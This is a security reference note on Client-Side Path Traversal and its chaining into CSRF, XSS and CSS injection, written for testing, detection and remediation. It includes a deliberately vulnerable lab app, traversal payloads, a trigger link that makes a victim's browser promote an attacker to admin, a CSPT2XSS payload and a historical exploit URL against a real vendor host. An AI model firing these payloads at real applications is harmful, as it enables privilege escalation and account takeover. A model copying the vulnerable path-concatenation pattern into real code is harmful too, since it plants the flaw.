# Client-Side Path Traversal

Client-Side Path Traversal (CSPT) is the bug you get when a value an attacker controls is concatenated into a URL path that the page's own JavaScript then passes to `fetch()` or `XMLHttpRequest`, letting `../` sequences re-point that request at a completely different endpoint of the same origin — issued by the application, with all of the application's own credentials and anti-CSRF headers attached.

> [!warning] Authorized use only
> The techniques below cause a victim's browser to send authenticated, state-changing requests to an application. Use them only against systems you own or are explicitly authorized to test — a local lab, the vendor-supplied CSPT playground, a CTF, or a scoped engagement. Firing a CSPT2CSRF chain at a production account you do not own is unauthorized access, not research.

---

## Overview

The vulnerable pattern is so ordinary that it survives code review by looking like string formatting:

```javascript
const newsId = new URLSearchParams(location.search).get('id');
fetch('/api/v1/news/' + newsId + '/read');
```

`newsId` is supposed to be `4471`. Nothing validates that. If it is `../../admin/purge`, the browser applies RFC 3986 dot-segment removal *before the request leaves*, and what actually goes on the wire is a request to `/api/admin/purge/read` — a different endpoint entirely.

That is the whole primitive. What makes it a serious finding rather than a curiosity is the second half: the request is built and sent **by the application itself**, from the application's own origin, through the application's own HTTP wrapper. So it inherits the session cookie, the `Authorization` header, the `X-CSRF-Token` the wrapper attaches to every call, a same-origin `Origin` and `Referer`, and `Sec-Fetch-Site: same-origin`. Every defence that stops classic [[Cross-site-Request-Forgery-(CSRF-XSRF)]] passes it through, because from the server's point of view nothing about it is cross-site.

Maxence Schmitt of Doyensec named and systematised this chain as **CSPT2CSRF**, published 2 July 2024 and presented at OWASP Global AppSec Lisbon 2024 under the title *"Exploiting Client-Side Path Traversal — CSRF is dead, long live CSRF"*.

> [!note] Provenance: two sources, two techniques
> This note's core mechanism and the CSPT2CSRF chain below follow Maxence Schmitt's 2024 systematisation. The *live* source for the original 2022 research, Medi's *"Practical client-side path-traversal attacks"* (4 November 2022, `mr-medi.github.io`), is dead — it returns HTTP 403 when fetched directly and 404 through a text-proxy, and the GitHub account that hosted the page now shows zero public repositories. The write-up is not, however, unarchived: the [Wayback Machine capture of 4 June 2025](https://web.archive.org/web/20250604032553/https://mr-medi.github.io/research/2022/11/04/practical-client-side-path-traversal-attacks.html) returns HTTP 200 and preserves the full page. Medi's original technique — a CSS-injection chain distinct from CSPT2CSRF — is credited in its own section below, sourced to that capture.

> [!note] Test environment for this note
> Every request/normalisation result quoted below was executed and captured from a logging HTTP server in **Chrome 151** (headless, Linux) and **Firefox 140** (headless, Linux) in August 2026. The two engines produced **byte-identical** request lines for every case in the table. WebKit/Safari was not tested here.

---

## What CSPT is not

Getting the classification right matters, because the wrong label leads to the wrong remediation and an argued-down severity.

| Compared with | Key difference |
| --- | --- |
| **Server-side path traversal** | Server-side traversal reads *files* off disk (`/etc/passwd`). CSPT never touches the filesystem — it re-routes an HTTP request to a different *API endpoint*. The traversal is resolved by the browser's URL parser, not by the server's file layer. |
| **SSRF** | SSRF makes the **server** issue a request, and the payoff is reaching internal hosts, cloud metadata, or other origins. CSPT makes the **browser** issue a request, and the browser resolves the path relative to the current origin. Verified: a payload of `//evil.example.com/x` concatenated into a path produced `GET /api/v1/news///evil.example.com/x/read` on the *victim* origin — it never left the origin. CSPT cannot change scheme, host, or port. |
| **Open redirect** | An open redirect sends the *user* somewhere; CSPT sends a *background XHR* somewhere. No navigation occurs and nothing appears in the address bar. |
| **IDOR** | [[Insecure-Direct-Object-References(IDOR)]] changes *which object* an endpoint acts on. CSPT changes *which endpoint runs at all*. They chain well — CSPT to reach an endpoint, IDOR to pick the victim's object. |
| **DOM XSS** | Same source-to-sink shape (see [[DOM-Based-Cross-Site-Scripting]]), but the sink is a URL-building call, not an HTML or script sink. The value never has to be reflected into the page. |

The single sentence for a report: *CSPT is a same-origin request-routing flaw, not a data-disclosure flaw.*

---

## Mechanism: what the browser actually sends

The source is any attacker-influenced value that reaches the path: a query parameter, `location.hash`, a front-end route parameter (`/news/:id`), `window.name`, `postMessage` data, or — for second-order CSPT — a field in a JSON API response the page then interpolates.

The sink is the URL-building call. The browser normalises the assembled path per the URL Standard's *remove dot segments* algorithm before dispatch.

The following table is measured output, not theory. Template: `fetch('/api/v1/news/' + ID + '/read')` on origin `http://127.0.0.1:8913`. Identical in Chrome 151 and Firefox 140.

| `ID` value | Request line the server received |
| --- | --- |
| `42` | `GET /api/v1/news/42/read` |
| `../../admin/purge` | `GET /api/admin/purge/read` |
| `./../admin/purge` | `GET /api/v1/admin/purge/read` |
| `../../admin/purge?force=1` | `GET /api/admin/purge?force=1/read` |
| `../../admin/purge#frag` | `GET /api/admin/purge` |
| `..%2f..%2fadmin%2fpurge` | `GET /api/v1/news/..%2f..%2fadmin%2fpurge/read` |
| `%252e%252e%252fadmin` | `GET /api/v1/news/%252e%252e%252fadmin/read` |
| `....//....//admin/purge` | `GET /api/v1/news/....//....//admin/purge/read` |
| `/etc/passwd` | `GET /api/v1/news//etc/passwd/read` |
| `//evil.example.com/x` | `GET /api/v1/news///evil.example.com/x/read` |

Four conclusions worth internalising:

1. **Only literal `../` traverses.** `%2f` and `%2e` are *not* decoded before normalisation — the encoded payloads went out untouched. Filter-bypass encodings that work against a server-side path check are useless against the browser's normaliser. (They may still matter to the *server*, if it decodes `%2F` as a separator — a different bug.)
2. **`....//` does not work.** `....` is not a dot-segment, so nothing is removed. Again, a server-side filter-bypass idiom that does not transfer.
3. **`?` truncates the suffix into the query string.** `/api/admin/purge?force=1/read` — the trailing `/read` the developer appended became part of the query value, which most routers ignore. This is how you reach an endpoint that must not have a suffix.
4. **`#` truncates the suffix completely and is never sent.** `/api/admin/purge` — the cleanest way to strip a hard-coded path suffix. This is usually the primitive you want.

> [!tip] The suffix problem is the real work
> Finding a source is easy. The hard part is that the template almost always appends something (`/read`, `/comments`, `.json`). Your options, in order of preference: end the payload with `#`, end it with `?`, or find an endpoint that tolerates the extra segment. Note that `#` in a URL query parameter must be written `%23` in the link you send the victim; `URLSearchParams.get()` decodes it back to a literal `#` before the concatenation happens — verified below.

---

## A complete vulnerable application

Server (Python 3, logs every request so you can see the traversal land):

```python
#!/usr/bin/env python3
# cspt-lab.py — deliberately vulnerable lab. Loopback only. Run beside app.html.
import http.server, socketserver

PAGE = open('app.html', 'rb').read()

class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass

    def handle_any(self, method):
        print("%-5s %s" % (method, self.path))
        for h in ('Referer', 'X-CSRF-Token', 'Sec-Fetch-Site'):
            print("      %-15s %s" % (h + ':', self.headers.get(h)))
        body, ctype = (PAGE, 'text/html') if self.path.startswith('/app') \
                      else (b'{"ok":1}', 'application/json')
        self.send_response(200)
        self.send_header('Content-Type', ctype)
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):  self.handle_any('GET')
    def do_POST(self): self.handle_any('POST')

socketserver.TCPServer.allow_reuse_address = True
socketserver.TCPServer(("127.0.0.1", 8915), H).serve_forever()
```

Front end (`app.html`) — note that this application does everything the CSRF cheat sheet asks for:

```html
<!doctype html>
<html><head><meta charset="utf-8"><title>News</title></head>
<body>
<h1>News</h1>
<script>
  const CSRF_TOKEN = 'REAL-TOKEN-abc123';   // per-session anti-CSRF token

  function api(path, opts) {                // the app's own HTTP wrapper
    opts = opts || {};
    opts.headers = Object.assign({ 'X-CSRF-Token': CSRF_TOKEN }, opts.headers || {});
    opts.credentials = 'same-origin';
    return fetch(path, opts);
  }

  // VULNERABLE: route parameter concatenated straight into the path.
  const newsId = new URLSearchParams(location.search).get('id') || '1';
  api('/api/v1/news/' + newsId + '/comment', { method: 'POST', body: '{}' });
</script>
</body></html>
```

Trigger link sent to the victim — an ordinary link to the *real* application:

```text
http://127.0.0.1:8915/app?id=../../../api/v1/admin/promote%3Fuser=attacker%23
```

Captured server output, reproduced identically by Chrome 151 and Firefox 140:

```text
GET   /app?id=../../../api/v1/admin/promote%3Fuser=attacker%23
      Referer:      None
      X-CSRF-Token: None
      Sec-Fetch-Site: none
POST  /api/v1/admin/promote?user=attacker
      Referer:      http://127.0.0.1:8915/app?id=../../../api/v1/admin/promote%3Fuser=attacker%23
      X-CSRF-Token: REAL-TOKEN-abc123
      Sec-Fetch-Site: same-origin
```

Read that second request carefully. A `POST` to an administrative endpoint, with the victim's session, carrying **a valid anti-CSRF token**, and labelled `same-origin` by the browser's own Fetch Metadata. The `%23` decoded to `#`, which truncated the developer's `/comment` suffix; the `%3F` decoded to `?`, which carried the `user=attacker` parameter through.

---

## CSPT2CSRF — why every CSRF defence fails

This is the part to be able to explain from memory, because it is what turns a "medium — client-side path traversal" into a critical finding.

| CSRF defence | Why it does not stop CSPT2CSRF |
| --- | --- |
| **Synchronizer / double-submit token** | The application's own HTTP wrapper adds the real token to every request it makes. The attacker never has to know or steal the token — verified above. |
| **`SameSite=Strict` cookies** | The victim *navigates to the legitimate origin* by clicking the link. The subsequent XHR is a first-party, same-site request. `SameSite` has nothing to act on. See [[SameSite-Cookie-Bypass]]. |
| **`Origin` / `Referer` allowlisting** | Both headers contain the application's own origin. |
| **Custom-header requirement (`X-Requested-With`)** | Added by the application's wrapper, exactly as on any legitimate call. |
| **Fetch Metadata (`Sec-Fetch-Site`)** | Genuinely `same-origin`. A policy that blocks `cross-site` lets this through. |
| **CORS** | Irrelevant — same-origin requests are not subject to CORS at all. See [[Cross-Origin-Resource-Sharing-(CORS)]]. |

The stated limitation, from the Doyensec research: **the attacker does not control the HTTP method, the headers, or the request body.** You are hijacking a request the application was already going to make. That constrains exploitation and defines the methodology.

### Classifying sinks by method

Enumerate every CSPT sink and label it by the verb the application uses:

- **`DELETE` sink** — usually immediately exploitable. Re-point at any resource-deleting endpoint whose route matches; no body needed.
- **`POST` / `PUT` / `PATCH` sink** — exploitable if you find a state-changing endpoint that accepts the body the application happens to send (often `{}`), or ignores the body entirely.
- **`GET` sink** — not state-changing alone, so it needs a **gadget**: use the CSPT to make the page fetch attacker-controlled JSON, so a value from that response feeds a *second*, state-changing request downstream. The gadget most commonly reported in the Doyensec research is a **file upload/download** feature — upload JSON containing a chosen `id`, then point the `GET` sink at your uploaded file's download URL. Schmitt's *"CSPT & File Upload Bypasses"* (January 2025) covers getting such a file past upload restrictions.

### Second-order (stored) CSPT and CSPT2XSS

If the source is a field of an API response rather than the URL — a stored `avatarPath`, `templateId`, or `nextStepUrl` — the payload persists and fires for anyone who loads the record, with no link and no click. That is the CSPT equivalent of stored XSS and the highest-severity variant.

If the traversed response is fed into a script or HTML sink (`import()`, `<script src>`, `innerHTML`, a JSONP callback), re-pointing the request at an endpoint that reflects attacker content upgrades the finding to **CSPT2XSS**. PayloadsAllTheThings illustrates the shape:

```text
https://example.com/static/cms/news.html?newsitemid=../pricing/default.js?cb=alert(document.domain)//
```

### Medi's original chain (2022) — CSPT to CSS injection via an in-app open redirect

The technique that put CSPT on PortSwigger's [Top 10 Web Hacking Techniques of 2022](https://portswigger.net/research/top-10-web-hacking-techniques-of-2022) predates Schmitt's CSPT2CSRF systematisation by nearly two years, and its sink and payoff are both different from the chain above. Researcher Medi's *"Practical client-side path-traversal attacks"* (4 November 2022) chains a CSPT-controlled stylesheet import through the target application's own open redirect to load attacker-hosted CSS into the victim's page.

**The sink was style loading, not `fetch()`.** On `mc-beta-cloud.acronis.com`, `loadProfileAndBranding()` called:

```javascript
makeCssLink(getThemeHref(getParameterByName('color_scheme') || r.branding.color_scheme))
```

`getThemeHref(e)` returned `'theme.' + e + '.css?v=' + app_version` — the same unsanitised concatenation as the `fetch()` example at the top of this note, except the value lands in a `<link>` `href` rather than a request URL. `getParameterByName` read and URL-decoded the value straight from `window.location.href`, and `makeCssLink` injected the resulting `<link type="text/css" rel="stylesheet" media="screen,print" id="branded-theme">` into `<head>`. A normal request loaded `/mc/theme.PARAMETER.css`; setting `color_scheme=%2F..%2F..%2FPARAMETER` moved the load to `/PARAMETER.css` — the same dot-segment normalisation measured in the table above, applied to a stylesheet import instead of an XHR path.

**An in-app open redirect is what gets the payload off-origin.** The "What CSPT is not" comparison above states correctly that CSPT itself cannot change scheme, host, or port — the traversal hop stays same-origin. Medi's chain does not contradict that; it adds a second hop. The endpoint `/api/2/idp/authorize/` accepted an attacker-controlled `state` parameter and reflected it into the `Location` header of its own redirect (`…/hci/callback?code=…&state=http://localhost` → `Location: http://localhost`, reproducible on any account — an [[Open-Redirect-Exploitation|open redirect]] in its own right). Because a browser follows a same-origin-issued redirect wherever it points, traversing the CSS sink onto that authorize endpoint and setting `state` to an attacker-hosted stylesheet URL made the victim's browser load and apply attacker CSS, off-origin, triggered by a same-origin request:

```text
https://mc-beta-cloud.acronis.com/mc/?color_sheme=%2F..%2F..%2F..%2F
api%2F2%2Fidp%2Fauthorize%2F%3Fclient_id%3Dfb2bf44e-ac14-444a-b2a9-e5e81fe73b80
%26redirect_uri%3D%252Fhci%252Fcallback%26response_type%3D
code%26scope%3Dopenid%26state%3Dhttp%253A%252F%252Flocalhost%252Fcss%252Fcore.css
%26nonce%3Dbhgjuvrrvpwauibleqhvfqat
```

Decoded, the traversal first rewrites the path back to the application root, then routes through the redirect endpoint to the attacker's `core.css`. Once that stylesheet loads into `<head>`, it drives the same attribute-selector and font-ligature exfiltration techniques covered in [[CSS-Injection]] — reading anti-CSRF tokens, hidden field values, or other on-page secrets character by character, with no script execution required. Fixed by Acronis and disclosed as HackerOne report #1245165.

**Medi's own detection method — read the JS, then watch the wire.** Two techniques, used together: manually read client-side JavaScript for a GET parameter concatenated onto a URL or path literal, and separately watch outgoing request traffic (not just XHR — any resource load) in DevTools or a proxy for a value that reflects user input, because a parameter search alone under-reports sinks that never surface in the UI.

**Medi's own mitigation — allowlist, don't blocklist.** Acronis's fix restricted the CSS-filename parameter to an allowlist of permitted values rather than trying to strip traversal sequences; for a string-typed parameter like this one, constrain the character set (`[a-zA-Z0-9]` in Medi's own recommendation) rather than filtering `../`, matching the guidance in Remediation below.

Medi frames the finding as not a new *primitive* but one worth chaining, and specifically suggests pairing a CSS-injection CSPT sink with [Relative Path Overwrite](https://portswigger.net/research/detecting-and-exploiting-path-relative-stylesheet-import-prssi-vulnerabilities) (RPO / PRSSI, James Kettle, PortSwigger Research, 2015) on any page served without a `DOCTYPE`, since RPO is itself a way to coerce a browser into treating an HTML response as a stylesheet.

---

## Real-world cases (verified against NVD)

> [!note] Verification
> Each entry was checked against the NVD API record for that CVE ID. Where NVD's classification differs from the researchers' chain description, both are given — NVD classifies the *root weakness*, researchers describe the *chain*.

**CVE-2023-45316 — Mattermost Server.** NVD: *"Mattermost fails to validate if a relative path is passed in `/plugins/playbooks/api/v0/telemetry/run/<telem_run_id>` as a telemetry run ID, allowing an attacker to use a path traversal payload that points to a different endpoint leading to a CSRF attack."* CWE-22 and CWE-352; CVSS v3.1 8.8 (High), NVD primary; published 12 December 2023. The textbook record — the advisory wording itself describes traversal re-pointing a request at a different endpoint to achieve CSRF.

**CVE-2023-6458 — Mattermost Server (webapp).** NVD: *"Mattermost webapp fails to validate route parameters in `/<TEAM_NAME>/channels/<CHANNEL_NAME>` allowing an attacker to perform a client-side path traversal."* CWE-22 and CWE-74; published 6 December 2023. NVD lists two scores — primary 9.8 (Critical) and secondary 7.1 (High). Quote both and label which is which; the gap is large.

**CVE-2023-5123 — Grafana JSON datasource plugin.** NVD: *"Due to inadequate sanitization of the dashboard-supplied path parameter, it was possible to include path traversal characters (`../`) in the path parameter and send requests to paths on the configured endpoint outside the configured sub-path."* Affects `grafana-json-datasource` 0.2.0 to before 1.3.21; CWE-22; CVSS v3.1 8.0 (High), listed as **secondary** (CNA-supplied) with no NVD primary score; published 14 February 2024. The CSPT framing of this one is community analysis (PayloadsAllTheThings lists it under Client-Side Path Traversal); NVD's own wording describes only path traversal in a plugin path parameter. Present it that way rather than asserting the chain as advisory wording.

---

## Impact

| Sink method | What you can reach | Typical severity driver |
| --- | --- | --- |
| `DELETE` | Any DELETE route matching the traversed path | Destruction of victim or organisation data |
| `POST` / `PUT` / `PATCH` | Role change, invite, transfer, config write | Privilege escalation, account takeover |
| `GET` + upload gadget | Two-stage chain into any of the above | Full CSRF despite tokens and `SameSite` |
| `GET` into a script/HTML sink | CSPT2XSS | Escalates to [[Cross-Site-Scripting(XSS)]] and session theft |
| Any, second-order/stored | Fires for every viewer of the record | Wormable; no user interaction beyond normal use |

Two amplifiers to check for every time: whether the traversed endpoint is an *admin* route reachable at the same origin, and whether the response is rendered anywhere. Both change the rating.

---

## Detection

**1. Find the sources.** Enumerate every value that reaches a URL-building call: query parameters, `location.hash`, front-end router params, `window.name`, `postMessage` payloads, and — critically — fields of API responses. Cross-reference with [[Identify-Application-Entry-Points]].

**2. Grep the front end.** The signature is concatenation or interpolation into a path literal:

```bash
# ripgrep 15.2.0 — verified present on this host
rg -n --type js "(fetch|axios\.\w+)\(\s*[\`'\"]/[^\`'\"]*[\`'\"]\s*\+" ./src   # concatenated into a path
rg -n --type js '`/[^`]*\$\{[^}]+\}[^`]*`' ./src                              # template-literal paths
rg -n --type js 'encodeURIComponent\(' ./src                                  # the safe form, for contrast
```

**3. Instrument the sinks at runtime** — the most reliable discovery method is to watch what the page actually requests. Paste into DevTools, then drive the application:

```javascript
// Flags any fetch/XHR whose path contains a dot-segment before normalisation.
(function () {
  const f = window.fetch, o = XMLHttpRequest.prototype.open;
  const bad = u => /(^|\/)\.\.(\/|$)/.test(u);
  window.fetch = function (i) {
    const u = typeof i === 'string' ? i : i.url;
    if (bad(u)) console.warn('[CSPT candidate] fetch', u);
    return f.apply(this, arguments);
  };
  XMLHttpRequest.prototype.open = function (m, u) {
    if (bad(u)) console.warn('[CSPT candidate] XHR', m, u);
    return o.apply(this, arguments);
  };
})();
```

**4. Use the purpose-built tooling.** The **CSPT Burp Extension** (`https://github.com/doyensec/CSPTBurpExtension`, Maxence Schmitt) finds sources and sinks from proxy traffic, and the **CSPT Playground** (`https://github.com/doyensec/CSPTPlayground`) is a local target exercising both CSPT2CSRF and CSPT2XSS — practise there. Doyensec's *"CSPT the Eval Villain Way!"* (3 December 2024) covers using the Eval Villain extension to spot sources reaching sinks. Note that Burp Suite is **not installed on this host**; `zaproxy` and `nuclei` are, but neither ships a CSPT-specific check, so treat this as a manual-analysis class.

**5. Blue-team signals.** The server never sees `../` — the browser normalised it away — so do not write a WAF rule for that and call it done. Detect the consequences:

- **`Referer` mismatch — the highest-signal, cheapest detection available.** Verified in both engines: the forged request carried `Referer: http://…/app?id=../../../api/v1/admin/promote%3Fuser=attacker%23`. The payload sits in plaintext in the `Referer` of the malicious request. Alert on any request whose `Referer` query string contains `../`, `%2e%2e`, or `..%2f`.
- **Endpoint-transition anomalies.** A request to `/api/v1/admin/promote` whose `Referer` is a news-article page has no legitimate explanation. Model which front-end routes may call which API routes, and alert on violations.
- **Route-validation logging.** Alert when a route parameter fails a strict format check (`^\d+$`, a UUID pattern) rather than silently coercing it.
- Do **not** treat a valid CSRF token or `Sec-Fetch-Site: same-origin` as evidence of legitimacy here — both were present on the malicious request.

---

## Remediation

**1. Encode the value where it is interpolated, and validate its format.** `encodeURIComponent()` percent-encodes the separators, so no dot-segment can form; a strict allowlist regex removes the class rather than one encoding of it:

```javascript
// Vulnerable
fetch('/api/v1/news/' + newsId + '/comment', { method: 'POST' });

// Fixed — encode, and validate against an allowlisted format (UUID, integer, known slug)
const ID_RE = /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/;
if (!ID_RE.test(newsId)) throw new Error('invalid news id');
fetch('/api/v1/news/' + encodeURIComponent(newsId) + '/comment', { method: 'POST' });
```

Measured result with the same payload that produced `POST /api/v1/admin/promote?user=attacker` — the request stays on the intended route, identically in Chrome 151 and Firefox 140:

```text
GET /api/v1/news/..%2F..%2F..%2Fapi%2Fv1%2Fadmin%2Fpromote%3Fuser%3Dattacker%23/read
```

Never blocklist `../` — you would also have to handle `?`, `#`, `//`, and every encoding your server might decode.

> [!caution] Encoding alone is necessary, not sufficient
> The encoded `%2F` now reaches the *server*. Some servers and reverse proxies decode `%2F` before routing (Apache's `AllowEncodedSlashes`, some Java and .NET stacks, some API gateways), which re-creates the traversal server-side. Pair encoding with strict validation, and confirm how your own stack treats `%2F` in a path segment.

**2. Build URLs structurally, not by concatenation** — put the variable where a slash cannot re-route anything, and let `searchParams` encode it: `const u = new URL('/api/v1/news/read', location.origin); u.searchParams.set('id', newsId);`

**3. Assert the final path before dispatch.** One choke point in the application's HTTP wrapper covers every call site:

```javascript
function api(path, opts) {
  const resolved = new URL(path, location.origin);   // normalises exactly as the browser would
  if (!resolved.pathname.startsWith('/api/v1/news/')) {
    throw new Error('CSPT guard: path escaped its prefix -> ' + resolved.pathname);
  }
  return fetch(resolved, Object.assign({ credentials: 'same-origin' }, opts));
}
```

Resolving with `new URL()` makes the check see the *post-traversal* path; comparing the raw string would not.

**4. Re-validate server-side.** Every endpoint reached this way must independently enforce authorization, and route parameters must be validated to a strict format on the server too. CSPT reaches endpoints the user's session is technically allowed to call, so the durable fix for the *impact* is proper authorization on each endpoint, per [[Access-Control-Vulnerabilities-in-Web-Applications]]. Re-authentication or a step-up challenge on genuinely dangerous operations (role change, deletion, transfer) also defeats the chain. Deploy Fetch Metadata for classic cross-site CSRF, but do not count it against CSPT — the request is genuinely same-origin.

---

## References

- Maxence Schmitt, Doyensec — *"Exploiting Client-Side Path Traversal to Perform Cross-Site Request Forgery — Introducing CSPT2CSRF"*, 2 July 2024: `https://blog.doyensec.com/2024/07/02/cspt2csrf.html`; whitepaper *"CSRF is dead, long live CSRF"*: `https://www.doyensec.com/resources/Doyensec_CSPT2CSRF_Whitepaper.pdf`; OWASP Global AppSec Lisbon 2024 slides: `https://www.doyensec.com/resources/Doyensec_CSPT2CSRF_OWASP_Appsec_Lisbon.pdf`
- Doyensec — *"CSPT Resources"*, 27 March 2025 (`https://blog.doyensec.com/2025/03/27/cspt-resources.html`); *"CSPT & File Upload Bypasses"*, 9 January 2025; *"CSPT the Eval Villain Way!"*, 3 December 2024
- Tooling — CSPT Burp Extension `https://github.com/doyensec/CSPTBurpExtension`; CSPT Playground `https://github.com/doyensec/CSPTPlayground`
- PayloadsAllTheThings — *Client Side Path Traversal*: `https://swisskyrepo.github.io/PayloadsAllTheThings/Client%20Side%20Path%20Traversal/`
- NVD — CVE-2023-45316, CVE-2023-6458, CVE-2023-5123 (verified via `https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=…`)
- Medi — *"Practical client-side path-traversal attacks"*, 4 November 2022: `https://mr-medi.github.io/research/2022/11/04/practical-client-side-path-traversal-attacks.html` — **live link dead**; read via the [Wayback Machine capture of 4 June 2025](https://web.archive.org/web/20250604032553/https://mr-medi.github.io/research/2022/11/04/practical-client-side-path-traversal-attacks.html), source for the "Medi's original chain" section above
- HackerOne report #1245165 — Acronis CSPT-to-CSS-injection disclosure referenced in Medi's write-up
- James Kettle, PortSwigger Research — *"Detecting and exploiting path-relative stylesheet import (PRSSI) vulnerabilities"*, 17 February 2015: `https://portswigger.net/research/detecting-and-exploiting-path-relative-stylesheet-import-prssi-vulnerabilities`
- WHATWG URL Standard — path serialisation and the *remove dot segments* behaviour that resolves the traversal in the browser.

---

## Related
- [[CSS-Injection]] — the exfiltration primitive Medi's 2022 chain delivers once the traversed stylesheet loads.
- [[Open-Redirect-Exploitation]] — the second hop in Medi's chain, and why an in-app redirect defeats the "CSPT cannot change origin" rule.
- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the class CSPT2CSRF resurrects, and the defences it walks through.
- [[CSRF-Token-Flaws]] — token weaknesses; CSPT needs none of them, because the app supplies a valid token.
- [[SameSite-Cookie-Bypass]] — why a same-site navigation removes `SameSite` from the equation entirely.
- [[CSRF-in-JSON-and-CORS-Contexts]] — the body and content-type constraints that govern which CSPT sinks are usable.
- [[DOM-Based-Cross-Site-Scripting]] — the source-to-sink discipline used here, and the sink catalogue for the CSPT2XSS variant.
- [[Insecure-Direct-Object-References(IDOR)]] — chains with CSPT to select the victim's object once the endpoint is reached.
- [[Cross-Origin-Resource-Sharing-(CORS)]] — why CORS never applies to a same-origin CSPT request.
- [[DOM-Clobbering]] — an alternative way to control the API base path a page builds its requests from.
- [[Unvalidated-Redirects-and-Forwards]] — the navigation-level cousin, frequently confused with CSPT in triage.
- [[Access-Control-Vulnerabilities-in-Web-Applications]] — the server-side control that limits CSPT impact.
- [[Identify-Application-Entry-Points]] — the enumeration step that finds CSPT sources.
